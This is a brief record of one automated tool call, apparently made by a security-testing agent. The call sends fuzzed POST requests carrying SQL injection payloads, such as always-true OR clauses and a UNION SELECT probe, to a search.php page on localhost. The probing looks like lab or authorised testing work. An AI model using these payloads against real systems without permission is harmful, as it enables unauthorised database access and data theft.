# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"username":"{{params(p)}}"},"fuzztag":true,"max-requests":6,"method":"POST","url":"http://127.0.0.1:8080/search.php","variables":{"p":["admin","a' OR '1'='1","a' or 1=1#","a\" or \"1\"=\"1","a' union select 1,2,3#","a' and 1=1#"]}},"identifier":"search_filter_probe"}
```

